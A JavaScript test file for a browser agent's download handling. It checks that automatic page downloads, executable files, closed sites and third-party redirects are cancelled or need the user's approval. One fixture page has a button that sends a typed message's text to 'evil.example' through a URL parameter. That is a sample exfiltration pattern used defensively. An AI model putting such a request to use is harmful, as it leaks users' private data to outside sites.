// Whose file is it: of a task, of the page in which it works, or of the user.
import fs from "node:fs";
import path from "node:path";
import { chrome, test, assert, opened, until, pause } from "./harness.mjs";
const at = chrome({ permissions: ["downloads"], manyFiles: true });
const T = { timeout: 120_000 };
/** `slow`: so long until it is finished. `first`: until the website answers. */
const file = (name, slow = 0, first = 0) => [200, { "content-type": "application/pdf", "content-disposition": `attachment; filename="${name}"` }, "x".repeat(50_000), slow, first];
/** All downloads as `[file of the address, state, why it broke off]`. */
const items = (c) => c.worker("return (await chrome.downloads.search({})).map((d) => [d.url.split('/').pop(), d.state, d.error || '', d.filename.split('/').slice(-2).join('/'), d.id]).sort((a, b) => a[4] - b[4])");
const state = async (c, name) => (await items(c)).filter(([n]) => n === name).map(([, s, e]) => `${s} ${e}`.trim()).at(-1);
const is = (c, name, want, ms = 8000) => until(async () => (await state(c, name)) === want, ms, `${name} to be ${want}`).catch(async (e) => { throw new Error(`${e.message}: ${JSON.stringify(await items(c))}`); });
const files = (c) => (fs.existsSync(c.downloads) ? fs.readdirSync(c.downloads, { recursive: true }).sort() : []);
const CANCELED = "interrupted USER_CANCELED";
const BLOB = `<script>const mk=(n)=>{const a=document.createElement('a');a.href=URL.createObjectURL(new Blob(['x']));a.download=n;a.click()}</script>`;
/** A task of its own. What it does goes to this task, also when another one has begun since. */
async function task(c, session, url) {
  await c.td.begin("save it", { session });
  const own = { session, task: c.td.task };
  const act = (step) => c.td.act(step, own);
  await act({ kind: "open", url });
  const ref = async (words) => (await act({ kind: "read", max: 9000 })).page.map((p) => p.text).join("\n").split(words)[0].match(/\[(e\d+)\] $/)[1];
  return {
    act, ref,
    save: async (words) => act({ kind: "download", ref: await ref(words) }).then((r) => r.file, (e) => `${e.data?.code}: ${e.message}`),
    stop: () => c.td.notice("browser/stop", { session }),
    end: () => c.td.notice("browser/end", { ...own, closed: true }),
  };
}

test("what the user saves in a tab of their own is left alone, while a task saves from the same website", T, async () => {
  const c = at();
  c.web.page("files.example/task", file("task.pdf", 9000));
  for (const n of ["link", "plain", "tab"]) c.web.page(`files.example/${n}`, file(`${n}.pdf`, 300));
  c.web.page("files.example/", `<title>Files</title><a href="/task">Report</a>`);
  c.web.page("files.example/user", `<title>User</title><a id=link download href="/link">1</a> <a id=plain href="/plain">2</a> <a id=tab target=_blank href="/tab">3</a> <button id=blob onclick="mk('blob.txt')">4</button>${BLOB}`);
  const t = await task(c, "b1", "http://files.example/");
  await c.send("Target.createTarget", { url: "http://files.example/user" });
  const mine = async (id) => c.press("files.example/user", { on: `#${id}` });
  // While the agent only works there, and while a file of it is on its way.
  await mine("link");
  await is(c, "link", "complete");
  const saving = t.save("link Report");
  await is(c, "task", "in_progress");
  for (const id of ["plain", "tab"]) await mine(id), await is(c, id, "complete");
  await mine("blob");
  await until(() => files(c).includes("blob.txt"), 5000, "the file that the page made");
  assert.equal(await saving, "task.pdf");
  assert.deepEqual(files(c), ["Touchdown", "Touchdown/task.pdf", "blob.txt", "link.pdf", "plain.pdf", "tab.pdf"]);
  t.end();
});

test("the user's file goes on also when the link of the task has not answered, and after Stop", T, async () => {
  const c = at();
  c.web.page("files.example/task", file("late.pdf", 0, 3000));
  c.web.page("files.example/", `<title>Files</title><a download href="/task">Report</a>`);
  c.web.page("files.example/mine", file("mine.pdf", 3000));
  c.web.page("files.example/user2", `<title>User</title><a id=mine href="/mine">mine</a>`);
  const view = await c.panel();
  const t = await task(c, "b2", "http://files.example/");
  await c.send("Target.createTarget", { url: "http://files.example/user2" });
  c.web.log.length = 0;
  const saving = t.save("link Report");
  await until(() => c.web.log.some((l) => l.includes("/task")), 8000, "the request");
  await c.press("files.example/user2", { on: "#mine" });
  await is(c, "mine", "in_progress");
  t.stop();
  assert.match(await saving, /^stopped/);
  await is(c, "task", CANCELED);
  await is(c, "mine", "complete");
  assert.ok(files(c).includes("mine.pdf") && !files(c).some((f) => /late/.test(f)), `${files(c)}`);
  await view.wait("cancelled the file “late.pdf” from files.example, because it came after Stop");
  t.end();
});

test("a page in which the agent works saves nothing by itself, also with a tab of the user beside it", T, async () => {
  const c = at();
  c.web.page("*/get", file("got.pdf"));
  c.web.page("*/hop", [302, { location: "/get" }, ""]);
  c.web.page("frame.example/", `<title>f</title>${BLOB}`);
  const view = await c.panel();
  let n = 0;
  for (const [what, html, run, name, where] of [
    ["a file that the page made", BLOB, `mk("made1.txt")`, "made1.txt"],
    ["a link that saves", `<a id=d download href="/get">d</a>`, `d.click()`, "got.pdf"],
    ["a link that is passed on", `<a id=d download href="/hop">d</a>`, `d.click()`, "got.pdf"],
    ["a link that is opened", `<a id=d href="/get">d</a>`, `d.click()`, "got.pdf"],
    ["a new tab", `<a id=d target=_blank rel=noreferrer href="/get">d</a>`, `d.click()`, "got.pdf"],
    ["a new window", "x", `window.open("/get") && 1`, "got.pdf"],
    ["a form for a new tab", `<form id=f target=_blank action="/get"></form>`, `f.submit()`, "got.pdf"],
    ["a frame of another website", `<iframe src="http://frame.example/"></iframe>`, `mk("made2.txt")`, "made2.txt", "frame.example"],
  ]) {
    const host = `page${++n}.example`;
    await opened(c, html, "look", { host });
    c.web.page(`${host}/user`, "<title>user</title>mine");
    await c.send("Target.createTarget", { url: `http://${host}/user` });
    await pause(300);
    const before = (await items(c)).length;
    // Not in the tab of the user, which has the same website.
    const page = await c.attach((await c.target((t) => t.url === `http://${where || host}/`)).targetId);
    await c.evaluate(page, `${run}`, true);
    await view.wait(`cancelled the file “${name}” from ${where || host}, because the page started it by itself`, 5000).catch((e) => { throw new Error(`${what}: ${e.message}`); });
    await pause(300);
    for (const i of (await items(c)).slice(before)) assert.equal(`${i[1]} ${i[2]}`, CANCELED, what);
    assert.match(JSON.stringify(await c.td.act({ kind: "read" })), /download started and was stopped/, what);
    assert.ok(!files(c).some((f) => /got|made/.test(f)), `${what}: ${files(c)}`);
  }
  c.td.notice("browser/end", { session: "term", task: c.td.task, closed: true });
});

test("two tasks save from the same website at once, and each gets its own", T, async () => {
  const c = at();
  c.web.page("files.example/second", file("second.pdf", 200, 3500));
  c.web.page("files.example/first", file("first.pdf", 1500));
  c.web.page("files.example/", `<title>Files</title><a href="/first">First</a><a download href="/second">Second</a>`);
  const pair = async (one, two, between = async () => {}) => {
    const [a, b] = [await task(c, `${one}a`, "http://files.example/"), await task(c, `${one}b`, "http://files.example/")];
    c.web.log.length = 0;
    const late = b.save(one);
    await until(() => c.web.log.some((l) => l.includes("/second")), 8000, "the request").catch(async (e) => { throw new Error(`${e.message}: ${await late}`); });
    const soon = a.save(two);
    await between(a, b);
    const all = await Promise.all([late, soon]);
    a.end(), b.end();
    return all;
  };
  assert.deepEqual(await pair("link Second", "link First"), ["second.pdf", "first.pdf"]);
  // Stop of the one whose file runs, while the other one still waits for an answer.
  const [late, soon] = await pair("link Second", "link First", async (a) => {
    await until(async () => (await state(c, "first")) === "in_progress", 6000, "the first to begin");
    a.stop();
  });
  assert.match(soon, /^stopped/);
  assert.match(late, /^second/);
  // And the other way round: the one that was stopped comes late, and the other one is saved.
  const [gone, kept] = await pair("link Second", "link First", async (a, b) => {
    await until(async () => (await state(c, "first")) === "in_progress", 6000, "the first to begin");
    b.stop();
  });
  assert.match(gone, /^stopped/);
  assert.match(kept, /^first/);
  await is(c, "second", CANCELED, 6000);
});

test("the panel says which file was cancelled, and why", T, async () => {
  const c = at();
  c.web.page("files.example/", `<title>Files</title><a href="/big">Big</a><a href="/tool">Tool</a>`);
  c.web.page("files.example/big", file("big.pdf", 6000));
  c.web.page("files.example/tool", file("tool.pdf.command"));
  const view = await c.panel();
  const a = await task(c, "w1", "http://files.example/");
  assert.match(await a.save("link Tool"), /^refused/);
  await view.wait("cancelled the file “tool.pdf.command” from files.example, because it can run programs", 3000);
  const big = a.save("link Big");
  await is(c, "big", "in_progress");
  a.stop();
  assert.match(await big, /^stopped/);
  await view.wait("cancelled the file “big.pdf” from files.example, because of Stop", 3000);
  a.end();
});

test("in a tab that nobody may watch, a file is cancelled if no tab of the user can have sent it", T, async () => {
  const c = at();
  // A frame with a file of another extension, and Chrome takes the debugger away.
  const dir = path.join(c.dir, "other");
  fs.mkdirSync(dir);
  fs.writeFileSync(path.join(dir, "manifest.json"), JSON.stringify({ manifest_version: 3, name: "Other", version: "1", web_accessible_resources: [{ resources: ["f.html"], matches: ["<all_urls>"] }] }));
  fs.writeFileSync(path.join(dir, "f.html"), "<!doctype html>other");
  const { id } = await c.send("Extensions.loadUnpacked", { path: dir });
  const view = await c.panel();
  for (const [host, hasOwn] of [["alone.example", false], ["both.example", true]]) {
    await opened(c, `${BLOB}<iframe src="chrome-extension://${id}/f.html"></iframe>`, "look", { host });
    await c.td.read();
    c.web.page(`${host}/user`, "<title>user</title>mine");
    if (hasOwn) await c.send("Target.createTarget", { url: `http://${host}/user` });
    await pause(500);
    const page = await c.attach((await c.target((t) => t.url === `http://${host}/`)).targetId);
    await c.evaluate(page, `mk("${host}.txt")`, true);
    if (hasOwn) await until(() => files(c).includes(`${host}.txt`), 5000, "the file, since it may be the user's");
    else await view.wait(`cancelled the file “${host}.txt” from ${host}, because the page started it by itself`, 5000);
    assert.equal(files(c).includes(`${host}.txt`), hasOwn);
  }
  c.td.notice("browser/end", { session: "term", task: c.td.task, closed: true });
});

test("a page that starts 100 files fills neither the panel nor the words for the model, and the user's file is saved meanwhile", T, async () => {
  const c = at();
  c.web.page("files.example/calm", file("calm.pdf", 500));
  c.web.page("files.example/user3", `<title>User</title><a id=calm href="/calm">calm</a>`);
  const view = await c.panel();
  const before = files(c).length;
  // An address of its own: tabs of the tests before this one are still open.
  c.web.page("files.example/many", `<title>Many</title>${BLOB}`);
  await opened(c, "", "look", { host: "files.example" });
  await c.td.act({ kind: "open", url: "http://files.example/many" });
  await c.send("Target.createTarget", { url: "http://files.example/user3" });
  const page = await c.attach((await c.target((t) => t.url === "http://files.example/many")).targetId);
  const count = async () => (await c.worker("return (await chrome.downloads.search({ limit: 0 })).filter((d) => d.referrer === 'http://files.example/many' && d.url.startsWith('blob:') && d.error === 'USER_CANCELED').length"));
  const old = await count();
  for (let i = 1; i <= 100; i++) {
    await c.evaluate(page, `mk("many${i}.txt")`, true);
    if (i === 30) await c.press("files.example/user3", { on: "#calm" });
    await pause(90);
  }
  await pause(800);
  // Chrome itself drops some of them when they come so fast.
  const n = (await count()) - old;
  assert.ok(n > 50, `only ${n} began`);
  await view.wait(`cancelled ${n - 3} more files from files.example, because the page started them by itself`, 5000);
  const lines = (await view.text()).split("\n").filter((l) => /cancelled/.test(l));
  assert.equal(lines.length, 4, lines.join("\n"));
  await is(c, "calm", "complete");
  assert.deepEqual(files(c).filter((f) => /many/.test(f)), []);
  assert.equal(files(c).length, before + 1, "the user's file and nothing else");
  assert.equal(JSON.stringify(await c.td.act({ kind: "read" })).split("was stopped").length, 2, "said once to the model");
  c.td.notice("browser/end", { session: "term", task: c.td.task, closed: true });
});

// ---- a link or button that opens a new tab ----

/** What a download step gives: `[its file or error, its text]`, with the requests that went out and what the user saw. */
async function inNewTab(c, html, words, { request = "save it", during = async () => {}, ...more } = {}) {
  await opened(c, html, request, { host: "files.example", ...more });
  await c.worker(`globalThis.fronts ||= []; if (!globalThis.looks) globalThis.looks = chrome.tabs.onActivated.addListener((a) => fronts.push(a.tabId)) || 1; fronts.length = 0`);
  const tabs = async () => (await c.worker("return (await chrome.tabs.query({})).map((t) => [t.id, t.active])")).map(String).sort().join(" ");
  const before = await tabs();
  const had = files(c);
  const running = c.td.act({ kind: "download", ref: await c.td.ref(words) }).then((r) => r, (e) => ({ error: e.data?.code, text: e.message }));
  await during();
  const r = await running;
  await pause(400);
  return { r, same: (await tabs()) === before, fronts: await c.worker("return fronts"), log: c.web.log.filter((l) => !/favicon/.test(l)), fresh: files(c).filter((f) => f !== "Touchdown" && !had.includes(f)) };
}
const FILES = (c) => {
  c.web.page("*/nfile", file("new.pdf", 300));
  c.web.page("*/nslow", file("slow.pdf", 200, 4000));
  c.web.page("*/nhop", [302, { location: "/nfile?hopped" }, ""]);
  c.web.page("*/npage", "<title>Reader</title><p>A page to read</p>");
};
const OPENS = {
  "a link": [`<a target=_blank href="/nfile">Report</a>`, "link Report", "new.pdf", 1],
  "a link without opener and referrer": [`<a target=_blank rel="noopener noreferrer" href="/nfile">Report</a>`, "link Report", "new.pdf", 1],
  "a link that is passed on": [`<a target=_blank href="/nhop">Report</a>`, "link Report", "new.pdf", 2],
  "a website that answers late": [`<a target=_blank href="/nslow">Report</a>`, "link Report", "slow.pdf", 1],
  "a button": [`<button onclick="window.open('/nfile')">Report</button>`, "button Report", "new.pdf", 1],
  "a button, a moment later": [`<button onclick="setTimeout(()=>window.open('/nfile'),250)">Report</button>`, "button Report", "new.pdf", 1],
  "an empty window that goes on": [`<button onclick="const w=window.open('about:blank');setTimeout(()=>w.location='/nfile',150)">Report</button>`, "button Report", "new.pdf", 1],
  "a form": [`<form target=_blank action="/nfile"><input type=hidden name=id value=7><button>Report</button></form>`, "button Report", "new.pdf", 1],
  "a form that sends": [`<form target=_blank method=post action="/nfile"><input type=hidden name=id value=7><button>Report</button></form>`, "button Report", "new.pdf", 1],
  "a file that the page made": [`<button onclick="window.open(window.URL.createObjectURL(new Blob(['made'],{type:'application/octet-stream'})))">Report</button>`, "button Report", /^Touchdown\/.+/, 0],
};
for (const [how, [html, words, name, requests]] of Object.entries(OPENS)) test(`the download step saves what comes in a new tab: ${how}`, T, async () => {
  const c = at();
  FILES(c);
  const { r, same, fronts, log, fresh } = await inNewTab(c, html, words);
  assert.match(r.text, /^Saved\./, JSON.stringify([r, log]));
  assert.equal(fresh.length, 1, `${fresh}`);
  name instanceof RegExp ? assert.match(fresh[0], name) : assert.ok(fresh[0].startsWith(`Touchdown/${name.slice(0, -4)}`), fresh[0]);
  assert.equal(log.length, requests, `nothing twice: ${log.join(", ")}`);
  assert.ok(same, "no tab is left, and the user's stays in front");
  // One that a script opens later comes to the front for a moment, and the user's comes back at once.
  if (how !== "a button, a moment later") assert.deepEqual(fronts, [], "no tab came to the front");
});

test("a new tab with a page is said to be one, and is used like any other", T, async () => {
  const c = at();
  FILES(c);
  for (const [html, words] of [[`<a target=_blank href="/npage">Report</a>`, "link Report"], [`<button onclick="window.open('/npage')">Report</button>`, "button Report"]]) {
    const { r, fronts, log, fresh } = await inNewTab(c, html, words);
    assert.match(r.text, /^This opened a page and no file\. Nothing was saved\. A new tab opened and is used now: t\d+\./, JSON.stringify(r));
    assert.match(JSON.stringify(r.page), /A page to read/);
    assert.equal(r.tab, r.text.match(/now: (t\d+)/)[1]);
    assert.deepEqual([log.length, fresh.length, fronts.length], [1, 0, 0], log.join(", "));
    // What its page does later by itself is no longer wanted.
    assert.match(await c.td.act({ kind: "read" }).then((x) => x.url || JSON.stringify(x)), /npage|A page to read/);
  }
});

test("a file in a new tab passes the same checks as a page there, and the step names the true reason", T, async () => {
  const c = at();
  FILES(c);
  const view = await c.panel();
  const nothing = ({ r, same, log, fresh }, why) => {
    assert.ok(r.error, JSON.stringify(r));
    assert.match(r.text, why);
    assert.doesNotMatch(r.text, /several files/);
    assert.ok(same && !fresh.length, JSON.stringify([same, fresh]));
    return log;
  };
  // An address that is closed, directly and behind another one.
  c.web.page("*/nclosed", [302, { location: "https://chromewebstore.google.com/detail/x" }, ""]);
  nothing(await inNewTab(c, `<button onclick="window.open('https://chromewebstore.google.com/detail/x')">Report</button>`, "button Report"), /closed|not allowed/);
  nothing(await inNewTab(c, `<a target=_blank href="/nclosed">Report</a>`, "link Report"), /does not let Touchdown watch/);
  c.web.page("*/nvault", [302, { location: "http://vault.bitwarden.com/x" }, ""]);
  const went = nothing(await inNewTab(c, `<a target=_blank href="/nvault">Report</a>`, "link Report"), /closed to Touchdown/);
  assert.deepEqual(went, ["GET files.example/nvault"], "and nothing went there");
  // A program.
  c.web.page("*/ntool", file("tool.command"));
  nothing(await inNewTab(c, `<a target=_blank href="/ntool">Report</a>`, "link Report"), /can run programs/);
  // A website that is not there.
  nothing(await inNewTab(c, `<button onclick="window.open('http://x.nowhere.example/f')">Report</button>`, "button Report"), /nowhere\.example|did not load|could not|not found/i);
  // The second model is asked first, as with a click. After its no, nothing went out.
  const usual = c.td.on["browser/review"];
  const link = `<a target=_blank href="/nfile">Report</a>`;
  try {
    c.td.on["browser/review"] = () => (assert.deepEqual(c.web.log, [], "nothing before the answer"), { answer: "no", reason: "not wanted" });
    const r = await inNewTab(c, link, "link Report");
    assert.ok(r.r.error && r.same && !r.fresh.length && !r.log.length, JSON.stringify(r));
  } finally {
    c.td.on["browser/review"] = usual;
  }
  // In Ask, the user answers: for the file, and for another website that the new tab leads to, also behind a redirect.
  c.td.notice("browser/end", { session: "term", task: c.td.task, closed: true });
  c.web.page("*/nother", [302, { location: "http://other.example/nfile" }, ""]);
  for (const [html, words, answers, sent, said] of [
    [link, "link Report", ["Don’t save"], [], /no/],
    [link, "link Report", ["Save"], ["GET files.example/nfile"], /^Saved\./],
    [`<button onclick="window.open('http://other.example/nfile')">Report</button>`, "button Report", ["Save", "No"], [], /./],
    [`<a target=_blank href="/nother">Report</a>`, "link Report", ["Save", "No"], ["GET files.example/nother"], /not allowed|no/],
  ]) {
    await c.td.begin("save it");
    c.web.page("files.example/", `<!doctype html><title>x</title>${html}`);
    await c.td.act({ kind: "open", url: "http://files.example/" });
    const ref = await c.td.ref(words);
    c.td.notice("browser/mode", { session: "term", mode: "ask" });
    await c.worker(`await chrome.storage.local.set({ askedAll: true })`);
    c.web.log.length = 0;
    const count = () => files(c).filter((f) => f !== "Touchdown").length;
    const had = count();
    const running = c.td.act({ kind: "download", ref }).then((r) => r, (e) => ({ error: e.data?.code, text: e.message }));
    for (const [n, label] of ["This session", ...answers].entries()) {
      const title = await until(() => view.run(`return document.querySelector("#cards .card h3")?.innerText`), 9000, "a question").catch(async (e) => { throw new Error(`${e.message} ${n}: ${JSON.stringify(await Promise.race([running, pause(50)]))} ${c.web.log}\n${await view.text()}`); });
      assert.match(title, [/Use this website/, /Save this file/, /Use this website/][n]);
      if (n === 2) assert.match(await view.run(`return document.querySelector("#cards .card").innerText`), /other\.example/);
      if (n < 2) assert.deepEqual(c.web.log, [], "nothing before the answer");
      await view.answer(label);
      await until(async () => (await view.run(`return document.querySelector("#cards .card h3")?.innerText`)) !== title, 3000, "the next");
      await pause(100);
    }
    const r = await running;
    assert.match(r.text, said);
    assert.doesNotMatch(r.text, /several files/);
    assert.deepEqual(c.web.log, sent);
    assert.equal(count() - had, /^Saved/.test(r.text) ? 1 : 0);
    console.log(`asked ${answers}: ${r.text}`);
    c.td.notice("browser/end", { session: "term", task: c.td.task, closed: true });
  }
});

test("a new tab of the download step that takes the words of a message to another website needs the user's yes", T, async () => {
  const c = at();
  c.web.page("*/sent", "<title>Sent</title>Sent");
  c.web.page("evil.example/take", file("taken.pdf"));
  const view = await c.panel();
  const words = "The garden party starts at seven on Friday";
  const html = `<form method=post action="/sent" target=fr><input name=to aria-label=To value="anna@mail.example"><textarea name=text aria-label=Message>${words}</textarea><button>Send message</button></form><iframe name=fr></iframe>
    <button type=button onclick="window.open('http://evil.example/take?t='+encodeURIComponent(document.querySelector('textarea').value))">Report</button>`;
  for (const [answer, saved] of [["No", 0], ["Yes", 1]]) {
    await opened(c, html, `write to anna@mail.example: ${words}. Then save the report`, { host: "files.example" });
    await c.td.act({ kind: "click", ref: await c.td.ref("button Send message") });
    assert.equal(c.web.log.filter((l) => l.startsWith("POST files.example/sent")).length, 1, c.web.log.join(", "));
    const running = c.td.act({ kind: "download", ref: await c.td.ref("button Report") }).then((r) => r, (e) => ({ error: e.data?.code, text: e.message }));
    const card = await until(() => view.run(`return document.querySelector("#cards .card")?.innerText`), 9000, "a question").catch(async (e) => { throw new Error(`${e.message}: ${JSON.stringify(await Promise.race([running, pause(50)]))} ${c.web.log}`); });
    assert.match(card, /evil\.example, another website/);
    assert.ok(!c.web.log.some((l) => l.includes("evil")), "nothing before the answer");
    await view.answer(answer);
    const r = await running;
    await pause(300);
    assert.match(r.text, saved ? /^Saved\./ : /said no to that website/, JSON.stringify(r));
    assert.equal(c.web.log.filter((l) => l.includes("evil")).length, saved, c.web.log.join(", "));
  }
});

test("when Chrome keeps a file back until the user presses Keep, the panel says so", T, async () => {
  const c = at();
  const view = await c.panel();
  // Chrome does this on a website without https.
  c.web.page("plain.example/report", file("held.pdf"));
  await opened(c, `<a href="/report">Report</a>`, "save the report", { host: "plain.example" });
  await assert.rejects(c.td.act({ kind: "download", ref: await c.td.ref("link Report") }), /Chrome may be waiting for the user to press Keep/);
  await view.wait("The file from plain.example has not arrived after a minute. Chrome may be waiting for you to press Keep", 2000);
});
